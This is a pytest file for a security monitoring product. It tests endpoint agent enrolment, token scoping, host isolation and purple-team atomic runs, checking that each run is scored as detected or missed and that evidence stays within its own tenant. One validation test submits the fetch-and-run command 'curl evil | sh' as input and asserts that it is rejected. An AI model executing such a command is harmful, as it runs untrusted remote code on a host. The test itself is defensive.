"""Endpoint agents and purple-team validation through the API and PostgreSQL."""
import os
import re
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

DB_URL = os.environ.get("SIEMLESS_TEST_DATABASE_URL")
db_only = pytest.mark.skipif(not DB_URL, reason="SIEMLESS_TEST_DATABASE_URL not set")
AGENT_CATALOG = Path(__file__).resolve().parents[2] / "agent" / "internal" / "atomic" / "catalog.go"


def test_server_and_agent_atomic_catalogs_match():
    from app.services.purple import CATALOG

    go_ids = set(re.findall(r'^\s*"([^"]+)":\s*\{ID:', AGENT_CATALOG.read_text(), re.M))
    assert go_ids == set(CATALOG), (go_ids, set(CATALOG))


@pytest.fixture
async def api(monkeypatch):
    import httpx
    from sqlalchemy import delete
    from sqlalchemy.ext.asyncio import AsyncSession, async_sessionmaker, create_async_engine

    import app.database as database
    from app.config import settings
    from app.deps import create_access_token
    from app.main import app
    from app.models.endpoint import Endpoint
    from app.models.rbac import APIToken

    engine = create_async_engine(DB_URL)
    Session = async_sessionmaker(engine, class_=AsyncSession, expire_on_commit=False)
    monkeypatch.setattr(database, "AsyncSessionLocal", Session)
    t = httpx.ASGITransport(app=app)
    admin = httpx.AsyncClient(transport=t, base_url="http://t/api/v1",
                              headers={"Authorization": f"Bearer {create_access_token(settings.ADMIN_USERNAME)}"})
    anon = httpx.AsyncClient(transport=t, base_url="http://t/api/v1")
    tag = uuid.uuid4().hex[:6]
    yield {"admin": admin, "anon": anon, "Session": Session, "tag": tag}
    await admin.aclose()
    await anon.aclose()
    async with Session() as db:
        await db.execute(delete(Endpoint).where(Endpoint.hostname.like(f"%{tag}%")))
        await db.execute(delete(APIToken).where(APIToken.description.like(f"%{tag}%")))
        await db.commit()
    await engine.dispose()


async def _enroll(api, atomic=False):
    enroll = (await api["admin"].post("/admin/tokens", json={"scope": "enroll", "description": f"enrol {api['tag']}"})).json()
    hdr = {"Authorization": f"Bearer {enroll['raw_token']}"}
    # The enroll token can enrol and nothing else.
    assert (await api["anon"].get("/events", headers=hdr)).status_code == 403
    r = await api["anon"].post("/endpoints/enroll", headers=hdr, json={
        "hostname": f"lab-{api['tag']}", "os": "linux", "arch": "amd64", "agent_version": "1.1.0",
        "ip_addresses": ["10.9.0.5"], "capabilities": {"atomic": atomic}, "atomic_opt_in": atomic})
    assert r.status_code == 200, r.text
    return r.json()["endpoint_id"], {"Authorization": f"Bearer {r.json()['token']}"}


@db_only
async def test_enrol_heartbeat_isolate_and_revoke(api):
    ep_id, agent = await _enroll(api)
    c = api["anon"]
    assert (await c.post("/endpoints/self/heartbeat", headers=agent, json={"ip_addresses": ["10.9.0.5"]})).status_code == 200
    # The endpoint token reaches only its own API and log shipping.
    assert (await c.get("/events", headers=agent)).status_code == 403
    assert (await c.get("/endpoints", headers=agent)).status_code == 403
    assert (await c.post("/ingest/lines", headers=agent, content="hello from the agent")).status_code == 202

    iso = await api["admin"].post(f"/endpoints/{ep_id}/isolate", json={"reason": "suspected compromise"})
    assert iso.status_code == 200 and iso.json()["status"] == "pending"
    cmds = (await c.get("/endpoints/self/commands", headers=agent)).json()
    assert [x["kind"] for x in cmds] == ["isolate"] and cmds[0]["params"] == {}   # no addresses or commands sent
    assert (await c.get("/endpoints/self/commands", headers=agent)).json() == []    # handed out once
    r = await c.post(f"/endpoints/self/commands/{cmds[0]['id']}/result", headers=agent,
                     json={"ok": True, "output": "nft table installed"})
    assert r.status_code == 200
    detail = (await api["admin"].get(f"/endpoints/{ep_id}")).json()
    assert detail["isolated"] is True and detail["commands"][0]["status"] == "done"

    inv = await c.post("/endpoints/self/inventory", headers=agent,
                       json={"packages": [{"name": "openssl", "version": "3.0.13"}, {"name": "bash", "version": "5.2"}]})
    assert inv.json()["packages"] == 2

    assert (await api["admin"].delete(f"/endpoints/{ep_id}")).status_code == 200
    assert (await c.post("/endpoints/self/heartbeat", headers=agent, json={})).status_code == 401


@db_only
async def test_purple_run_detected_and_missed(api):
    from app.models.alert import Alert
    from app.models.event import SecurityEvent
    from app.models.purple import PurpleRun
    from app.models.rule import CorrelationRule
    from app.services import purple
    from sqlalchemy import select

    ep_id, agent = await _enroll(api, atomic=True)
    c = api["anon"]
    bad = await api["admin"].post("/purple/runs", json={"endpoint_id": ep_id, "test_id": "curl evil | sh"})
    assert bad.status_code == 422
    run = (await api["admin"].post("/purple/runs", json={"endpoint_id": ep_id, "test_id": "T1018-arp-cache"})).json()
    assert run["status"] == "queued"
    [cmd] = (await c.get("/endpoints/self/commands", headers=agent)).json()
    assert cmd == {"id": cmd["id"], "kind": "atomic", "params": {"test_id": "T1018-arp-cache"}}
    await c.post(f"/endpoints/self/commands/{cmd['id']}/result", headers=agent, json={"ok": True, "output": "ip neigh show: 3 entries"})

    async with api["Session"]() as db:
        assert (await db.get(PurpleRun, run["id"])).status == "executed"
        # Telemetry from the host after the test, cited by an alert of the expected rule -> detected.
        rule = (await db.execute(select(CorrelationRule).where(
            CorrelationRule.rule_uid == "lnx-arp-cache-discovery"))).scalar_one_or_none()
        if rule is None:  # the test DB is not seeded from the library
            from app.services.detection.library import load_library
            spec = next(s for s in load_library() if s.id == "lnx-arp-cache-discovery")
            rule = CorrelationRule(id=uuid.uuid4(), **spec.to_rule_kwargs())
            db.add(rule)
            await db.flush()
        ev = SecurityEvent(id=uuid.uuid4(), timestamp=datetime.now(timezone.utc), log_source="t", log_type="auditd",
                           severity="low", category="process", hostname=f"lab-{api['tag']}", message="ip neigh show")
        db.add(ev)
        db.add(Alert(id=uuid.uuid4(), title="arp", severity="low", status="open", rule_id=rule.id, event_ids=[str(ev.id)],
                     hit_count=1))
        await db.commit()
        assert await purple.evaluate(db) >= 1
        r = await db.get(PurpleRun, run["id"])
        await db.refresh(r)
        assert r.status == "detected" and r.details["time_to_detect_seconds"] >= 0

    run2 = (await api["admin"].post("/purple/runs", json={"endpoint_id": ep_id, "test_id": "T1053.003-crontab"})).json()
    [cmd2] = (await c.get("/endpoints/self/commands", headers=agent)).json()
    await c.post(f"/endpoints/self/commands/{cmd2['id']}/result", headers=agent, json={"ok": True, "output": "ok"})
    async with api["Session"]() as db:
        await purple.evaluate(db, now=datetime.now(timezone.utc) + timedelta(minutes=10))
        assert (await db.get(PurpleRun, run2["id"])).status == "missed"
    cov = (await api["admin"].get("/purple/coverage")).json()
    assert cov["T1018"]["status"] == "detected" and cov["T1053.003"]["status"] == "missed"


async def _run_atomic(api, ep_id, agent, test_id):
    run = (await api["admin"].post("/purple/runs", json={"endpoint_id": ep_id, "test_id": test_id})).json()
    [cmd] = (await api["anon"].get("/endpoints/self/commands", headers=agent)).json()
    await api["anon"].post(f"/endpoints/self/commands/{cmd['id']}/result", headers=agent, json={"ok": True, "output": "ok"})
    return run["id"]


@db_only
async def test_purple_evidence_is_this_run_and_this_tenant_only(api):
    from sqlalchemy import select

    from app.models.alert import Alert
    from app.models.event import SecurityEvent
    from app.models.purple import PurpleRun
    from app.models.rule import CorrelationRule
    from app.services import purple
    from app.services.detection.library import load_library

    ep_id, agent = await _enroll(api, atomic=True)
    host = f"lab-{api['tag']}"
    first = await _run_atomic(api, ep_id, agent, "T1018-arp-cache")
    async with api["Session"]() as db:
        rule = (await db.execute(select(CorrelationRule).where(
            CorrelationRule.rule_uid == "lnx-arp-cache-discovery"))).scalar_one_or_none()
        if rule is None:
            spec = next(s for s in load_library() if s.id == "lnx-arp-cache-discovery")
            rule = CorrelationRule(id=uuid.uuid4(), **spec.to_rule_kwargs())
            db.add(rule)
            await db.flush()
        ev = SecurityEvent(id=uuid.uuid4(), timestamp=datetime.now(timezone.utc), log_source="t", log_type="auditd",
                           severity="low", category="process", hostname=host, message="ip neigh show")
        # Another customer's host with the same name, alerting on the same rule, after the second run.
        other = SecurityEvent(id=uuid.uuid4(), timestamp=datetime.now(timezone.utc) + timedelta(seconds=5),
                              log_source="t", log_type="auditd", severity="low", category="process",
                              hostname=host, message="ip neigh show", tenant_id="someone-else")
        db.add_all([ev, other])
        db.add(Alert(id=uuid.uuid4(), title="arp", severity="low", status="open", rule_id=rule.id,
                     event_ids=[str(ev.id)], hit_count=1))
        await db.commit()
        await purple.evaluate(db)
        assert (await db.get(PurpleRun, first)).status == "detected"
    # The same test again a moment later, with no new telemetry of its own.
    second = await _run_atomic(api, ep_id, agent, "T1018-arp-cache")
    async with api["Session"]() as db:
        db.add(Alert(id=uuid.uuid4(), title="arp other tenant", severity="low", status="open", rule_id=rule.id,
                     event_ids=[str(other.id)], hit_count=1, tenant_id="someone-else"))
        await db.commit()
        await purple.evaluate(db, now=datetime.now(timezone.utc) + timedelta(minutes=10))
        r = await db.get(PurpleRun, second)
        await db.refresh(r)
        # Neither the first run's alert nor another tenant's alert counts for this run.
        assert r.status == "missed", r.alert_ids
